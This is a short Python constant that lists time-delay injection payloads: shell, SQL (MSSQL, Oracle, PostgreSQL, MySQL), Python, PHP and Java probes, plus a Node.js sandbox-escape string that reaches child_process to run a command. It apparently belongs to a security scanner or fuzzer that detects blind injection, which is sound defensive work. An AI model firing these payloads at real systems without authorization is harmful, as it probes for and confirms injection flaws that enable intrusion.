TIMEOUT_PAYLOADS: list[str] = [
    "__import__('time').sleep(10)",
    "; sleep 10",
    "'; WAITFOR DELAY '0:0:10'--",
    "DBMS_LOCK.SLEEP(10);",
    "pg_sleep(10)",
    "SELECT sleep(10);",
    "<?php sleep(10); ?>",
    "ping -i 10 127.0.0.1 >/dev/null",
    "Thread.sleep(10000);",
    "[].constructor.constructor('return process')().mainModule.require('child_process').execSync('sleep 10')"
]